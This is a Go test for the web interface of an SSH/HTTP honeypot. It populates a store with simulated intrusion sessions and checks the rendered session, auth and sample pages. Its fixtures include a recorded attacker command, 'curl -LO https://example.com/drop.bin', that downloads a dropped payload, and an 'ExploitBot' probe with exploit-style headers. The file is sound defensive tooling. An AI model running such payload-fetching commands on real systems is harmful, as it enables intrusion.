package ui

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestUIRoutes(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		if err := st.Close(); err != nil {
			t.Error(err)
		}
	}()

	now := time.Date(2026, 12, 4, 15, 0, 0, 0, time.UTC)
	if err := st.SaveSession(ctx, &store.Session{
		SID:        "abc123",
		Env:        "solaris11",
		Hostname:   "t4-gw01",
		OS:         "Oracle Solaris 11.2 SPARC",
		Arch:       "sun4v",
		User:       "root",
		AuthMethod: "password",
		RemoteAddr: "203.0.113.5:1234",
		RemoteIP:   "203.0.113.5",
		LocalAddr:  "10.0.0.1:2222",
		StartTime:  now,
		EndTime:    now.Add(10 * time.Second),
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.AppendEvent(ctx, &store.Event{SID: "abc123", TS: now, Kind: "cmd", Input: "uname -a", Output: "SunOS\n"}); err != nil {
		t.Fatal(err)
	}
	if err := st.LinkSessionConnection(ctx, "abc123", "full-connection-id"); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordAuth(ctx, &store.AuthAttempt{SID: "full-connection-id", User: "root", Method: "password", Secret: "<secret>", Accepted: true}); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordAuth(ctx, &store.AuthAttempt{SID: "failed-connection", User: "guest", Method: "publickey", Secret: "ssh-ed25519 test", Accepted: false}); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordSSHRequest(ctx, "full-connection-id", "env", "LANG=en_US.UTF-8", []byte{1, 2}, true); err != nil {
		t.Fatal(err)
	}
	digest, _, err := st.PutBlob(ctx, []byte("dropped sample payload longer than 32 bytes"), now)
	if err != nil {
		t.Fatal(err)
	}
	if err := st.RecordSampleRef(ctx, &store.SampleRef{
		SHA256:  digest,
		SID:     "abc123",
		TS:      now,
		Op:      "write",
		Path:    "/tmp/drop.bin",
		Command: "curl -LO https://example.com/drop.bin",
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordSampleRef(ctx, &store.SampleRef{
		SHA256:  digest,
		SID:     "abc123",
		TS:      now.Add(time.Second),
		Op:      "read",
		Path:    "/tmp/drop.bin",
		Command: "file /tmp/drop.bin",
	}); err != nil {
		t.Fatal(err)
	}

	srv, err := NewServer(st, "127.0.0.1", 0)
	if err != nil {
		t.Fatal(err)
	}
	handler := srv.Handler()

	checks := map[string][]string{
		"/": {"abc123"},
		"/session/abc123": {
			"full-connection-id",
			"&lt;secret&gt;",
			"LANG=en_US.UTF-8",
			"0102",
			"uname -a",
			"SunOS",
			"Samples Referenced",
			"https://sha256.is/",
			"curl -LO https://example.com/drop.bin",
			"file /tmp/drop.bin",
		},
		"/auth": {"failed-connection", "ssh-ed25519 test", "&lt;secret&gt;"},
		"/samples": {
			"Captured Samples",
			"https://sha256.is/",
			"/session/abc123",
			"curl -LO https://example.com/drop.bin",
			"file /tmp/drop.bin",
		},
	}
	for path, wants := range checks {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, path, http.NoBody)
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Errorf("GET %s = %d, want 200", path, rec.Code)
			continue
		}
		for _, want := range wants {
			if !strings.Contains(rec.Body.String(), want) {
				t.Errorf("GET %s body missing %q\nbody=%s", path, want, rec.Body.String())
			}
		}
		if rec.Header().Get("Content-Security-Policy") == "" || rec.Header().Get("X-Frame-Options") != "DENY" ||
			rec.Header().Get("X-Content-Type-Options") != "nosniff" {
			t.Errorf("GET %s missing security headers: %v", path, rec.Header())
		}
	}

	postRec := httptest.NewRecorder()
	handler.ServeHTTP(postRec, httptest.NewRequest(http.MethodPost, "/", http.NoBody))
	if postRec.Code != http.StatusMethodNotAllowed {
		t.Errorf("POST / = %d, want 405", postRec.Code)
	}

	// HTTP session displays Client HTTP Headers table.
	if err := st.SaveSession(ctx, &store.Session{
		SID:           "http-deadbeef",
		Env:           "ubuntu-amd64",
		Hostname:      "ml-node-01",
		OS:            "Ubuntu 24.04.5 LTS",
		Arch:          "x86_64",
		User:          "www-data",
		AuthMethod:    "http/nextjs-rsc",
		ClientVersion: "ExploitBot/1.0",
		RemoteAddr:    "198.51.100.88:44444",
		RemoteIP:      "198.51.100.88",
		LocalAddr:     "10.0.0.1:80",
		StartTime:     now,
		EndTime:       now.Add(time.Second),
	}); err != nil {
		t.Fatal(err)
	}
	if err := st.LinkSessionConnection(ctx, "http-deadbeef", "http-deadbeef"); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordSSHRequest(ctx, "http-deadbeef", "http-header", "Next-Action: deadbeef", nil, false); err != nil {
		t.Fatal(err)
	}
	if err := st.RecordSSHRequest(ctx, "http-deadbeef", "http-header", "X-Forwarded-For: 10.1.2.3", nil, false); err != nil {
		t.Fatal(err)
	}
	httpRec := httptest.NewRecorder()
	handler.ServeHTTP(httpRec, httptest.NewRequest(http.MethodGet, "/session/http-deadbeef", http.NoBody))
	if httpRec.Code != http.StatusOK {
		t.Fatalf("GET /session/http-deadbeef = %d, want 200", httpRec.Code)
	}
	for _, want := range []string{"Client HTTP Headers", "Next-Action", "deadbeef", "X-Forwarded-For", "10.1.2.3"} {
		if !strings.Contains(httpRec.Body.String(), want) {
			t.Errorf("GET /session/http-deadbeef missing %q\nbody=%s", want, httpRec.Body.String())
		}
	}

	// Protocol filter on index separates SSH and HTTP sessions.
	sshIdx := httptest.NewRecorder()
	handler.ServeHTTP(sshIdx, httptest.NewRequest(http.MethodGet, "/?proto=ssh", http.NoBody))
	if !strings.Contains(sshIdx.Body.String(), "abc123") || strings.Contains(sshIdx.Body.String(), "http-deadbeef") {
		t.Errorf("GET /?proto=ssh unexpected body: %s", sshIdx.Body.String())
	}
	httpIdx := httptest.NewRecorder()
	handler.ServeHTTP(httpIdx, httptest.NewRequest(http.MethodGet, "/?proto=http", http.NoBody))
	if !strings.Contains(httpIdx.Body.String(), "http-deadbeef") || strings.Contains(httpIdx.Body.String(), "abc123") {
		t.Errorf("GET /?proto=http unexpected body: %s", httpIdx.Body.String())
	}
}
